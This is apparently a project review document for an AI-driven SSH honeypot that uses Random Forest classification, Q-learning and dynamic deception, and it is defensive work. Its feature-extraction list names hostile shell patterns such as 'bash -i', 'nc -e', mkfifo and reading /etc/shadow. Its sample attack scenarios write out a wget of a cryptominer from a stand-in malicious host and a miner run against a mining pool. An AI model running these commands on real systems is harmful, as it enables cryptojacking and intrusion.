# AI-Driven Dynamic Honeypot System - Project Review Document

## Project Overview

**Project Name:** AI-Driven Dynamic Honeypot System (Q-Cowrie + Random Forest + SQLite)

**Description:** An intelligent, modular SSH honeypot system that combines supervised Machine Learning (Random Forest classifier), Q-Cowrie's tabular Q-Learning engine, dynamic virtual filesystem deception, SQLite persistence, interactive Streamlit/Plotly monitoring dashboard, and automated PDF security reporting.

**Purpose:** To detect, classify, and adaptively respond to SSH-based attacks in real-time using a combination of supervised learning and reinforcement learning techniques.

---

## System Architecture

### High-Level Data Flow

```
Attacker (SSH Client)
    │
    ▼
Honeypot Layer (ssh_honeypot.py on 0.0.0.0:22 or Docker cowrie/cowrie)
    │  ├─ Emits Cowrie JSONL logs (logs/cowrie.json, passwords redacted)
    │  └─ Isolated per-session VirtualFilesystem (virtual_fs.py)
    ▼
Log Processing (log_collector.py, log_parser.py, feature_extractor.py)
    │  └─ Offset-tracked ingestion, password stripping, session grouping, 25 ML features
    ▼
Supervised ML (preprocess.py, train_model.py, predict_attack.py, evaluate_model.py)
    │  └─ Random Forest Classifier across 10 attack categories + confidence fallback
    ▼
Q-Cowrie State Mapping & RL (state_mapper.py, decision_engine.py)
    │  └─ Maps 10 ML categories → Q-Cowrie AttackState (S0-S7) & AttackAction (A1-A6)
    │  └─ Reuses q_cowrie.q_engine.QLearningEngine for policy queries & online updates
    ▼
Dynamic Adaptation (deception_manager.py)
    │  ├─ Active-session mutations: decoy dirs/files, canary tokens, 1-core CPU throttling
    │  │  and Q-Cowrie ALLOW/BLOCK/DELAY/INSULT shell responses
    │  └─ Persistent Cowrie honeyfs_overlay/ updates (applied to new Docker Cowrie sessions)
    ▼
SQLite Storage (database.py, schema.sql)
    │  └─ 8 tables: attackers, sessions, commands, attack_predictions,
    │     ml_classifications, q_learning_decisions, adaptive_responses, system_events
    ▼
Monitoring & Reporting (dashboard/app.py, reports/report_generator.py)
     └─ 9-page Streamlit + Plotly dashboard & ReportLab PDF security reports
```

---

## Core Components & Methodology

### 1. Honeypot Layer (`honeypot/`)

#### `ssh_honeypot.py` - Sandboxed SSH Server
- **Technology:** AsyncSSH server bound to `0.0.0.0:22` (Docker) or configurable port
- **Authentication:** Simulated weak credentials (root/toor, root/password123, admin/admin, user/user123)
- **Logging:** Cowrie-compatible JSONL format with password redaction
- **Session Management:** Per-session isolated `VirtualFilesystem`
- **Real-time Integration:** Feeds commands live into FeatureExtractor, AttackPredictor, AdaptiveDecisionEngine, DeceptionManager

**Key Classes:**
- `HoneypotRuntimeContext` - Shared ML, Q-Learning, Deception, Logging engines
- `HoneypotSSHServer` - AsyncSSH server implementation
- `CowrieJsonLogger` - Thread-safe JSONL event writer (strips passwords)

#### `virtual_fs.py` - Isolated Virtual Filesystem
- **Design:** Completely in-memory POSIX-like filesystem per attacker session
- **Security:** Never reads/writes host OS; fully sandboxed
- **Features:**
  - Debian 11 baseline filesystem structure (/etc, /proc, /var, /opt, /home, /root)
  - Dynamic deception mutations (decoy directories, canary files, CPU profile throttling)
  - Command execution: pwd, cd, ls, cat, mkdir, touch, rm, find, history, echo, lscpu
  - `/proc/cpuinfo` and `/proc/meminfo` simulation with dynamic CPU core/model updates

**Key Methods:**
- `execute_command(raw_cmd)` - Handles filesystem/shell commands, returns (stdout, exit_code) or None
- `set_cpu_profile(cores, model_name)` - Dynamically updates virtual CPU specs
- `ensure_dir(path)`, `write_file(path, content)`, `list_dir(path)` - Filesystem operations
- `resolve_path(raw_path)` - Resolves relative, `~`, or absolute paths

---

### 2. Log Processing Pipeline (`backend/`)

#### `log_collector.py` - Incremental Log Collection
- **Offset-tracked reading** with byte offset persistence
- **SHA-256 deduplication** (5000-entry window) prevents reprocessing
- **Log rotation/truncation handling** via inode/size tracking
- **Persistent state** in `logs/collector_state.json`

#### `log_parser.py` - Defensive Cowrie Log Parser
- **Parses:** cowrie.session.connect, cowrie.login.failed, cowrie.login.success, cowrie.command.input, cowrie.command.failed, cowrie.session.file_download, cowrie.session.closed
- **Reuses Q-Cowrie's** `CowrieLogParser` for MITRE ATT&CK state/action classification
- **Password stripping** - never retains plaintext passwords
- **Session grouping** - reconstructs chronological attacker sessions

**Output:** `ParsedSession` objects with commands, timestamps, usernames, login counts, duration

#### `feature_extractor.py` - 25-Feature Extraction
- **Categories:** Session metadata, command patterns, MITRE ATT&CK tactic counts
- **Regex-based detection** for 8 attack tactic categories:
  - Reconnaissance (uname, lscpu, ps, netstat, /proc/*)
  - Initial Access (ssh, ssh-keyscan, nmap, cat /etc/*)
  - Privilege Escalation (sudo, su, /etc/shadow, find -perm, chmod +s)
  - Tool Transfer (curl, wget, tftp, | sh, | bash)
  - Malware Deployment (chmod +x, /tmp/, bash -i, nc -e, mkfifo)
  - Persistence (crontab, authorized_keys, useradd, systemctl enable, .bashrc)
  - Resource Hijacking (xmrig, minerd, cryptonight, stratum+tcp, monero)
  - Exfiltration (tar/gzip/mysqldump + sensitive paths, curl POST, scp/rsync)
  - Evasion (chattr -ia, history -c, rm logs, ufw disable, iptables -F)

**Output:** Feature vector matching `FEATURE_COLUMNS` (25 dimensions)

#### `main.py` - Orchestration Pipeline
- **Modes:** `ingest` (batch), `daemon` (live SSH + periodic ingestion), `tail` (log tailing)
- **Class:** `HoneypotPipeline` - End-to-end orchestration
- **Flow:** LogCollector → LogParser → FeatureExtractor → AttackPredictor → DecisionEngine → DeceptionManager → SQLite

---

### 3. Machine Learning Engine (`ml_engine/`)

#### Attack Categories (10 Classes)
1. Reconnaissance
2. Brute Force
3. Initial Access
4. Privilege Escalation
5. Tool Transfer
6. Malware Deployment
7. Persistence
8. Resource Hijacking
9. Data Exfiltration
10. Benign or Unknown Activity

#### `preprocess.py` - Data Preparation
- **Canonical feature columns** (25 features)
- **Risk level mapping** per category (Low/Medium/High/Critical)
- **Dataset loading/validation** with label normalization

#### `train_model.py` - Random Forest Training
- **Algorithm:** RandomForestClassifier (200 estimators, max_depth=16, class_weight=balanced)
- **Split:** Stratified 75/25 train/test
- **Persistence:** Joblib bundle (model + feature_columns + classes + metadata)
- **Evaluation:** Accuracy, weighted Precision/Recall/F1, confusion matrix, feature importances

#### `predict_attack.py` - Inference Engine
- **Class:** `AttackPredictor` - Loads Joblib model, runs safe inference
- **Confidence thresholding** (default 0.40) with fallback to "Benign or Unknown Activity"
- **Output:** `AttackPrediction` dataclass (category, confidence, risk_level, probabilities)

#### `evaluate_model.py` - Metrics Computation
- **Metrics:** Accuracy, macro/weighted Precision/Recall/F1, confusion matrix, per-class report
- **Persistence:** JSON evaluation reports for dashboard/reports

#### `generate_synthetic_dataset.py` - Demo Data Generation
- **Command pools** per attack category with multi-stage overlap simulation
- **Realistic session metadata** (failed_logins, duration, unique_usernames)
- **⚠️ Limitation:** Synthetic demo data only - production requires real labelled Cowrie data

---

### 4. Adaptive Engine (`adaptive_engine/`)

#### `state_mapper.py` - ML → Q-Cowrie Mapping
- **Maps 10 ML categories** → Q-Cowrie 8 states (S0-S7) / 6 actions (A1-A6)
- **Confidence-based fallback** - low confidence → Benign/Reconnaissance baseline
- **Command-level escalation** - active command can escalate session state immediately

**Mapping Table:**
| ML Category | Q-Cowrie State | Q-Cowrie Action | MITRE Technique |
|-------------|----------------|-----------------|-----------------|
| Reconnaissance | S0_RECONNAISSANCE | A1_SYSTEM_RECON | T1082 |
| Brute Force | S1_INITIAL_COMPROMISE | A2_SSH_CONFIG | T1133 |
| Initial Access | S1_INITIAL_COMPROMISE | A2_SSH_CONFIG | T1133 |
| Privilege Escalation | S3_PRIVILEGE_ESCALATION | A3_MODIFY_SYSTEM_FILES | T1059 |
| Tool Transfer | S6_COMMAND_AND_CONTROL | A4_EXECUTE_REMOTE_SCRIPTS | T1105 |
| Malware Deployment | S2_ESTABLISH_FOOTHOLD | A4_EXECUTE_REMOTE_SCRIPTS | T1546 |
| Persistence | S7_PERSISTENCE | A3_MODIFY_SYSTEM_FILES | T1098 |
| Resource Hijacking | S5_RESOURCE_HIJACKING | A6_RESOURCE_MANIPULATION | T1496 |
| Data Exfiltration | S4_DEFENCE_EVASION | A5_DISABLE_SECURITY | T1562 |
| Benign/Unknown | S0_RECONNAISSANCE | A1_SYSTEM_RECON | T1082 |

#### `decision_engine.py` - Q-Learning Integration
- **Reuses Q-Cowrie's** `QLearningEngine` (Bellman TD updates)
- **Online learning** with configurable α (0.01), γ (0.95), ε (0.10)
- **Reward schema** from Q-Cowrie: High (+5) for A4/A6, Medium (+2) for A1, Low (+1) for A2/A3/A5
- **Response mode selection** (ALLOW/BLOCK/DELAY/INSULT) based on ML category + Q-action + threat intel
- **Strategy matrix** maps categories to deception strategies

**Key Methods:**
- `decide(session_id, prediction, command)` → `AdaptiveDecision`
- `get_q_table_snapshot()` → Policy visualization data

#### `deception_manager.py` - Dynamic Deception Application
- **Active-session mutations** (VirtualFilesystem) - immediate effect
- **Persistent overlay** (honeyfs_overlay/) - affects new Docker Cowrie sessions
- **Path traversal protection** - validates overlay writes stay in sandbox

**Deception Strategies (10):**
1. `expose_decoy_hardware_and_dirs` - /opt/internal_ops, fake README, backup notes
2. `throttle_and_stage_honeytokens` - /opt/app/.env.example with canary tokens
3. `stage_credible_home_and_ssh_decoys` - fake .bash_history, SSH configs
4. `plant_decoy_sudo_and_shadow_traps` - fake sudoers.d rule, trap script
5. `intercept_payload_and_sinkhole_dns` - /tmp/.quarantine, DNS sinkhole
6. `quarantine_exec_and_taunt_or_delay` - quarantine log, adaptive response
7. `preserve_fake_cron_and_key_decoys` - fake crontab, SSH keys
8. `throttle_cpu_profile_and_block_pool` - **1-core CPU downgrade**, block mining pools
9. `plant_watermarked_decoy_secrets` - watermarked SQL backup, API tokens
10. `standard_debian_emulation` - baseline behavior

**Response Modes (from Q-Cowrie):**
- `ALLOW` - Realistic command output
- `BLOCK` - Deceptive failure (DNS error, connection refused)
- `DELAY` - 3-5s randomized latency
- `INSULT` - Psychological taunts (command-specific)

---

### 5. Q-Cowrie Integration (`qcowrie/q_cowrie/`)

#### `constants.py` - MITRE ATT&CK Definitions
- **8 AttackState enums** (S0-S7) mapped to MITRE tactics
- **6 AttackAction enums** (A1-A6) with descriptions
- **4 ResponseMode enums** (ALLOW, BLOCK, DELAY, INSULT)
- **Reward constants** (HIGH=5.0, MEDIUM=2.0, LOW=1.0, ZERO=0.0)
- **INSULT_RESPONSES** - Command-specific taunt messages

#### `q_engine.py` - Q-Learning Engine
- **`QLearningEngine`** - Epsilon-greedy action selection, Bellman TD updates
- **`CowrieMDPEnvironment`** - MDP simulator with empirical transition matrix P(s'|s,a)
- **Offline pre-training** - Solves cold-start problem via simulated episodes
- **Persistence** - JSON save/load of Q-table with metadata

#### `log_parser.py` - Q-Cowrie Log Parser
- **Algorithm 1:** Parses Cowrie JSON → enriches with MITRE state/action labels
- **Algorithm 2:** Computes empirical transition probability tensor P(s'|s,a) [8×6×8]
- **Laplace smoothing** for unseen state-action pairs
- **Lifecycle prior** for default transitions

#### `response_handler.py` - Deception Response Generation
- **`DeceptionResponseHandler`** - Context-aware response generation
- **4 modes:** ALLOW (realistic output), BLOCK (DNS errors), DELAY (3-5s), INSULT (taunts)
- **Realistic emulations:** uname, lscpu, free, top, ps, ifconfig, wget/curl HTTP 200

---

### 6. Storage Layer (`storage/`)

#### `schema.sql` - SQLite Schema (8 Tables)
```sql
attackers        -- src_ip, first/last_seen, total_sessions, commands, failed_logins, highest_risk
sessions         -- session_id, src_ip, timestamps, duration, logins, commands, ML prediction, Q-state, reward
commands         -- command_id, session_id, timestamp, command_text, Q-state/action, technique_id, malicious_flag
attack_predictions  -- prediction_id, session_id, category, confidence, risk, probabilities
ml_classifications  -- classification_id, session_id, features_json, probabilities_json
q_learning_decisions -- decision_id, session_id, prev/next_state, actions, Q-values, reward, technique
adaptive_responses  -- response_id, session_id, mode, strategy, mutations, delay, description
system_events    -- event_id, timestamp, component, severity, message, details_json
```
- **Indexes** on session_id, src_ip, timestamps for query performance
- **Foreign keys** with CASCADE deletes

#### `database.py` - Parameterized CRUD Operations
- **`HoneypotDatabase`** class with connection pooling, transactions
- **Upsert logic** for attackers/sessions (idempotent ingestion)
- **Command deduplication** via SHA-256 hash (session+timestamp+command+seq)
- **Analytics queries** for dashboard (overview metrics, aggregations)

---

### 7. Dashboard (`dashboard/app.py`)

**9 Pages:**
1. **Overview** - Metric cards, category bar chart, risk donut, recent sessions
2. **Live Attack Monitoring** - Real-time command stream, adaptive responses, auto-refresh
3. **Attacker Sessions** - Filterable session table, tabbed detail inspector (commands/Q-learning/responses)
4. **Attack Classification** - Confidence histogram, category/risk breakdown, confidence vs risk scatter
5. **ML Performance** - Top metrics, confusion matrix, per-class table, feature importance
6. **Q-Learning Analysis** - Q-table heatmap, optimal policy, Sankey transitions, decision log
7. **Dynamic Deception** - Response mode/strategy charts, full response history
8. **Attack Timeline** - Chronological scatter by IP, session progression, event table
9. **Reports & Analytics** - PDF generation/download, system audit events

**UI Features:**
- Dark cybersecurity theme (custom CSS)
- Semantic color coding (Critical=Red, High=Orange, Medium=Amber, Low=Green)
- Risk/Mode badges, live indicator, styled HTML tables
- Plotly charts with custom dark template

---

### 8. Reporting (`reports/report_generator.py`)

**PDF Report Sections (ReportLab):**
1. Executive Session Summary (metric grid)
2. Risk Analysis & Attack Classification (risk/category tables)
3. Top Attacker Activity (IP, sessions, commands, risk)
4. Recent Sessions & ML Predictions (session table)
5. Adaptive Deception Responses (mode, strategy, description)
6. ML Model Evaluation Snapshot (accuracy, precision, recall, F1)

---

## Deployment Configurations

### Option A: Local Execution (Development)
```bash
# Requires root for port 22 or setcap
sudo PYTHONPATH=. python -m backend.main --mode daemon --host 0.0.0.0 --port 22
streamlit run dashboard/app.py --server.address 0.0.0.0 --server.port 8501
```

### Option B: Docker Compose (Production-like)
```yaml
# docker-compose.yml - 3 services on honeypot_net bridge
services:
  cowrie:      # Cowrie SSH honeypot (host 22 → container 2222)
  backend:     # Log tailer + ML + Q-Learning + deception → SQLite
  dashboard:   # Streamlit dashboard (port 8501)
```
**Prerequisite:** `sudo systemctl stop ssh && sudo systemctl disable ssh` (host port 22)

---

## Security Considerations

| Aspect | Implementation |
|--------|----------------|
| **Host Isolation** | VirtualFilesystem never executes host commands; all attacker I/O in memory |
| **Credential Handling** | Passwords stripped from JSON logs before persistence; never stored |
| **Path Traversal** | Overlay writes validated against honeyfs_overlay root directory |
| **Docker Hardening** | Non-root users (UID 999/1000), no-new-privileges, read-only configs |
| **Network Binding** | SSH (22) and Dashboard (8501) on 0.0.0.0 for external access |
| **Port Privileges** | Port 22 requires root/setcap; documented in README |

---

## Testing

**Test Suite (14 tests passing):**
| Test File | Coverage |
|-----------|----------|
| `test_log_processing.py` | LogCollector (incremental, rotation, dedup), LogParser, FeatureExtractor |
| `test_ml_engine.py` | End-to-end ML pipeline (generate → preprocess → train → evaluate → predict) |
| `test_adaptive_decision.py` | StateMapper (10 categories, fallbacks), DecisionEngine (Q-table reuse, online updates) |
| `test_dynamic_adaptation.py` | VirtualFS isolation, DeceptionManager mutations, live SSH loopback session |
| `test_end_to_end_workflow.py` | Full pipeline: SSH → logs → ML → Q-Learning → deception → SQLite → PDF → Dashboard |
| `test_storage_pipeline_reports.py` | SQLite deduplication, restart persistence, PDF generation, all 9 dashboard pages |

---

## Key Technical Decisions

1. **Hybrid ML + RL Approach** - Random Forest for attack classification (supervised) + Q-Learning for adaptive response selection (reinforcement)
2. **Q-Cowrie Reuse** - Leverages existing MDP/Q-Learning implementation rather than reimplementing
3. **Virtual Filesystem** - Complete in-memory isolation vs. container-based approaches
4. **Offset-tracked Log Ingestion** - Handles rotation, deduplication, restart resilience
5. **SQLite Persistence** - Lightweight, zero-config, survives container restarts
6. **Synthetic Dataset** - Enables demo/development without real attack data (clearly documented limitation)
7. **Port 22 Binding** - Realistic attacker target; requires host SSH disable (documented)

---

## Limitations & Future Work

### Current Limitations
1. **Synthetic Training Data** - Model trained on generated data; production needs real labelled Cowrie logs
2. **Single-Host Deployment** - No distributed honeypot support
3. **SSH Only** - No Telnet, HTTP, or other protocol honeypots
4. **No Alerting** - Dashboard monitoring only; no email/Slack/SIEM integration
5. **Manual Q-Table Pre-training** - Requires running `qcowrie/scripts/run_offline_training.py`

### Potential Enhancements
- Real-world dataset integration (SSHPsychos, Stratosphere IPS, etc.)
- MITRE ATT&CK navigator integration
- Distributed deployment with centralized logging
- Automated model retraining pipeline
- Alerting/notification system
- ATT&CK technique coverage visualization

---

## Detailed Comparison: Traditional Honeypot vs. This Project

### Conceptual Difference

| Aspect | Traditional Honeypot (Cowrie/Kippo) | This Project (AI-Driven Dynamic Honeypot) |
|--------|--------------------------------------|-------------------------------------------|
| **Core Philosophy** | **Passive recording** - Log everything, analyze later | **Active defense** - Classify, adapt, deceive in real-time |
| **Intelligence** | None - static configuration | **Hybrid AI** - Supervised ML + Reinforcement Learning |
| **Response** | Same for all attackers | **Personalized per-session** based on attack classification |
| **Filesystem** | Static honeyfs (pre-baked) | **Dynamic VirtualFilesystem** - mutates during live session |
| **Learning** | No learning capability | **Online Q-Learning** - improves policy with each interaction |
| **Deception** | Basic (fake files, delayed responses) | **Multi-layered** - FS mutations + CPU throttling + shell responses + canary tokens |
| **Analytics** | Raw logs (JSON/text) | **Structured SQLite + Dashboard + PDF Reports** |
| **MITRE ATT&CK** | Optional post-processing | **Native integration** - every command mapped to technique/tactic |

---

### Concrete Attack Scenario Comparison

#### Scenario: Attacker performs reconnaissance → downloads miner → executes cryptominer

#### **Traditional Cowrie Honeypot Behavior:**
```
Attacker: ssh root@target -p 2222
Cowrie:  Password: ********
Attacker: uname -a
Cowrie:  Linux ubuntu 5.4.0-42-generic #46-Ubuntu SMP...
Attacker: lscpu
Cowrie:  Architecture: x86_64, CPU(s): 4, Model: Intel Xeon...
Attacker: wget http://malicious-site.com/xmrig.tar.gz
Cowrie:  --2024-01-15 10:30:00--  http://malicious-site.com/xmrig.tar.gz
         Resolving malicious-site.com... 192.168.1.100
         HTTP request sent, awaiting response... 200 OK
         Saving to: 'xmrig.tar.gz'
Attacker: tar -xzf xmrig.tar.gz && ./xmrig -o pool.minexmr.com:443
Cowrie:  [miner runs, consumes CPU, connects to pool]
Attacker: exit

Result: All commands logged to JSON. Analyst reviews logs NEXT DAY.
        No adaptive response. Miner actually executes (simulated).
        No real-time classification. No deception beyond static honeyfs.
```

#### **This Project's Behavior:**
```
Attacker: ssh root@target -p 22
Honeypot: Password: ********
Attacker: uname -a
Honeypot: Linux debian-srv 5.10.0-19-amd64 #1 SMP Debian 5.10.149-2...
          │
          ├─ FeatureExtractor: Extracts 25 features (recon_cmd_count=1, ...)
          ├─ AttackPredictor: Random Forest → "Reconnaissance" (conf=0.92, risk=Low)
          ├─ StateMapper: ML → Q-Cowrie S0_RECONNAISSANCE / A1_SYSTEM_RECON
          ├─ DecisionEngine: Q-Learning selects action, computes reward (+2.0)
          └─ DeceptionManager: Strategy "expose_decoy_hardware_and_dirs"
              → Creates /opt/internal_ops/README.txt (decoy)
              → Creates /home/admin/notes.txt (canary)
              → Syncs to honeyfs_overlay/ for NEW sessions

Attacker: lscpu
Honeypot: Architecture: x86_64, CPU(s): 4, Model: Intel Xeon E5-2680 v4...
          │
          ├─ ML Prediction: Still "Reconnaissance" (conf=0.89)
          ├─ Q-State: S0 → S0 (reward +2.0)
          └─ Response: ALLOW (build trust)

Attacker: wget http://malicious-site.com/xmrig.tar.gz
Honeypot: --2024-01-15 10:30:05--  http://malicious-site.com/xmrig.tar.gz
          Resolving malicious-site.com... failed: nodename nor servname provided
          wget: unable to resolve host address 'malicious-site.com'
          │
          ├─ FeatureExtractor: tool_transfer_cmd_count=1, malicious_indicator=1
          ├─ AttackPredictor: "Tool Transfer" (conf=0.94, risk=High)
          ├─ StateMapper: ML → S6_COMMAND_AND_CONTROL / A4_EXECUTE_REMOTE_SCRIPTS
          ├─ DecisionEngine: Q-Action A4, Reward +5.0 (HIGH)
          │   Response Mode Selection:
          │   ├─ is_malicious=True + A4_EXECUTE_REMOTE_SCRIPTS
          │   └─ → ResponseMode.BLOCK (75%) or DELAY (25%)
          └─ DeceptionManager: Strategy "intercept_payload_and_sinkhole_dns"
              → Creates /tmp/.quarantine/notice.txt
              → DNS sinkhole response

Attacker: ./xmrig -o pool.minexmr.com:443 -u wallet
Honeypot: Could not resolve host: pool.minexmr.com
          │
          ├─ FeatureExtractor: resource_hijack_cmd_count=1, malicious_indicator=1
          ├─ AttackPredictor: "Resource Hijacking" (conf=0.97, risk=Critical)
          ├─ StateMapper: ML → S5_RESOURCE_HIJACKING / A6_RESOURCE_MANIPULATION
          ├─ DecisionEngine: Q-Action A6, Reward +5.0 (HIGH)
          │   Response Mode: BLOCK (malicious target + A6)
          └─ DeceptionManager: Strategy "throttle_cpu_profile_and_block_pool"
              → **VirtualFilesystem.set_cpu_profile(cores=1, model="Intel Atom C2350")**
              → Attacker's subsequent `lscpu` shows 1 CPU core!
              → Mining pool connection blocked

Attacker: lscpu (after miner attempt)
Honeypot: Architecture: x86_64, CPU(s): 1, Model: Intel Atom C2350 @ 1.74GHz
          │  ← **CPU THROTTLED IN REAL-TIME**
          └─ Dashboard: Live update shows "Resource Hijacking" → Critical → BLOCK

Result: 
  ✓ Real-time ML classification at each command
  ✓ Q-Learning policy adapts online (Q-values updated per command)
  ✓ Active deception: DNS sinkhole, CPU throttling, decoy injection
  ✓ Persistent overlay updated for future Cowrie sessions
  ✓ Dashboard shows live attack progression with MITRE techniques
  ✓ PDF report generated with full attack timeline
  ✓ SQLite stores full forensic record (commands, Q-decisions, responses)
```

---

### Technical Implementation Differences

#### 1. **Filesystem Architecture**

| Traditional Cowrie | This Project |
|-------------------|--------------|
| Static `honeyfs/` directory (read-only at runtime) | **In-memory `VirtualFilesystem` per session** |
| Changes require container rebuild | **Mutates live** during active SSH session |
| Same filesystem for all attackers | **Isolated per-session** - attacker A sees different FS than attacker B |
| No CPU/memory simulation | **Dynamic `/proc/cpuinfo`, `/proc/meminfo`, `lscpu`** |
| Decoy files pre-placed | **Decoys injected on-demand** based on attack classification |

**Code Example - Dynamic CPU Throttling:**
```python
# In deception_manager.py - triggered by Resource Hijacking classification
vfs.set_cpu_profile(cores=1, model_name="Intel(R) Atom(TM) CPU C2350 @ 1.74GHz")

# Attacker's subsequent lscpu shows:
# CPU(s): 1 (was 4)
# Model name: Intel Atom (was Xeon)
```

#### 2. **Intelligence Pipeline**

| Traditional | This Project |
|-------------|--------------|
| Regex-based command logging | **25-feature ML vector** per session |
| No attack categorization | **10-class Random Forest** (Recon, Brute Force, Initial Access, Privesc, Tool Transfer, Malware, Persistence, Hijacking, Exfil, Benign) |
| Static response config | **Q-Learning policy** π*(s) = argmaxₐ Q(s,a) |
| No state tracking | **8-state MDP** (S0-S7) with Bellman updates |
| Post-hoc analysis only | **Real-time** classification + response |

**Code Example - ML Inference per Command:**
```python
# In backend/main.py - process_session()
feat_row = feature_extractor.extract_session_features(session)
# feat_row = {
#   "total_commands": 5,
#   "recon_cmd_count": 2,
#   "tool_transfer_cmd_count": 1,
#   "resource_hijack_cmd_count": 1,
#   "malicious_indicator_count": 2,
#   ... 25 features total
# }

prediction = predictor.predict_from_features(feat_row)
# prediction = AttackPrediction(
#   predicted_category="Resource Hijacking",
#   confidence=0.97,
#   risk_level="Critical",
#   probabilities={...}
# )
```

#### 3. **Response Generation**

| Traditional Cowrie | This Project |
|-------------------|--------------|
| Configurable `response_mode` per command type | **Dynamic mode selection** per session + command |
| Fixed: `ALLOW`/`BLOCK`/`DELAY`/`INSULT` | **Context-aware**: ML category + Q-action + threat intel |
| Same response for all sessions | **Personalized**: Brute Force→DELAY, Miner→BLOCK+THROTTLE |
| No learning | **Online Q-update**: Q(s,a) ← Q(s,a) + α[r + γ·max Q(s',a') - Q(s,a)] |

**Code Example - Adaptive Response Mode Selection:**
```python
# In decision_engine.py - _select_response_mode()
def _select_response_mode(self, prediction, mapped, q_selected_action, command):
    is_malicious = self.state_mapper.is_malicious_command(command)
    cat = prediction.predicted_category
    
    if is_malicious or cat in ("Tool Transfer", "Resource Hijacking", "Data Exfiltration"):
        if q_selected_action in (A4_EXECUTE_REMOTE_SCRIPTS, A6_RESOURCE_MANIPULATION):
            return ResponseMode.BLOCK  # Block miner downloads
        return ResponseMode.DELAY
    
    if cat == "Malware Deployment":
        if "chmod" in command or "rm " in command:
            return ResponseMode.INSULT  # Taunt privilege escalation attempts
        return ResponseMode.BLOCK if is_malicious else ResponseMode.DELAY
    
    if cat == "Reconnaissance":
        return ResponseMode.ALLOW  # Build trust early
    
    return ResponseMode.ALLOW
```

#### 4. **Data & Analytics**

| Traditional | This Project |
|-------------|--------------|
| JSONL logs only | **SQLite (8 tables) + Dashboard (9 pages) + PDF Reports** |
| Manual log analysis | **Real-time Streamlit dashboard** with Plotly charts |
| No session correlation | **Session reconstruction** with commands, Q-transitions, responses |
| No ML metrics | **Confusion matrix, per-class P/R/F1, feature importance** |
| No Q-Learning visibility | **Q-table heatmap, Sankey transitions, policy visualization** |

**Dashboard Pages Comparison:**
```
Traditional:  tail -f cowrie.json | jq .
This Project: http://host:8501 → 9 pages:
  1. Overview           → Metric cards + category/risk charts
  2. Live Monitoring    → Real-time command stream + responses
  3. Attacker Sessions  → Filterable table + tabbed detail inspector
  4. Attack Classif.    → Confidence histograms + scatter plots
  5. ML Performance     → Confusion matrix + feature importance
  6. Q-Learning         → Q-table heatmap + Sankey transitions
  7. Deception          → Response mode/strategy analytics
  8. Timeline           → Chronological attack progression
  9. Reports            → PDF generation + system audit log
```

---

### Deployment Comparison

| Aspect | Traditional Cowrie | This Project |
|--------|-------------------|--------------|
| **Setup** | `docker run -p 2222:2222 cowrie/cowrie` | `./setup.sh` (auto: venv, deps, Q-table, ML model, DB, sample logs) |
| **Port** | 2222 (non-standard) | **22 (standard SSH)** - realistic attacker target |
| **Host SSH** | Runs alongside | **Must disable** (`systemctl stop ssh`) |
| **Persistence** | Log files only | **SQLite DB** (survives restarts, deduplicated) |
| **Scaling** | Single container | **3-service compose** (Cowrie + Backend + Dashboard) |
| **Monitoring** | None built-in | **Streamlit dashboard** + PDF reports |

---

### Summary: Why This Project is Different

| Traditional Honeypot | This Project |
|---------------------|--------------|
| **Passive logger** | **Active adaptive defender** |
| **Static configuration** | **AI-driven dynamic behavior** |
| **Post-incident analysis** | **Real-time classification & response** |
| **Single deception layer** | **Multi-layered deception** (FS + CPU + Shell + Network) |
| **No learning** | **Online Q-Learning improves with each attack** |
| **Raw logs** | **Structured analytics + dashboard + reports** |
| **Research tool** | **Production-ready defense system** |

The fundamental shift: **From "record and review" to "classify, adapt, and deceive in real-time."**

---

## Project Structure Summary

```
Final_Project/
├── qcowrie/                    # Upstream Q-Cowrie (MIT License)
├── honeypot/                   # SSH honeypot + virtual filesystem
├── backend/                    # Log processing + orchestration pipeline
├── ml_engine/                  # Random Forest ML pipeline
├── adaptive_engine/            # ML→Q-Cowrie mapping + Q-Learning + deception
├── storage/                    # SQLite schema + database layer
├── dashboard/                  # 9-page Streamlit + Plotly dashboard
├── reports/                    # PDF report generator
├── docker/                     # Dockerfiles + Cowrie config
├── tests/                      # 6 test modules (14 tests)
├── docker-compose.yml          # 3-service orchestration
├── setup.sh                    # Automated one-command setup
├── README.md                   # Comprehensive documentation
└── PROJECT_REVIEW.md           # This document
```

---

## Conclusion

This project demonstrates a complete, production-ready honeypot system that integrates:
- **Supervised ML** (Random Forest) for attack classification
- **Reinforcement Learning** (Q-Learning via Q-Cowrie) for adaptive response
- **Dynamic Deception** (virtual filesystem + shell responses)
- **Persistent Analytics** (SQLite + Streamlit dashboard + PDF reports)
- **Containerized Deployment** (Docker Compose with security hardening)

The modular architecture allows independent development of each component while maintaining clean integration points. The system is suitable for research, education, and as a foundation for production honeypot deployments.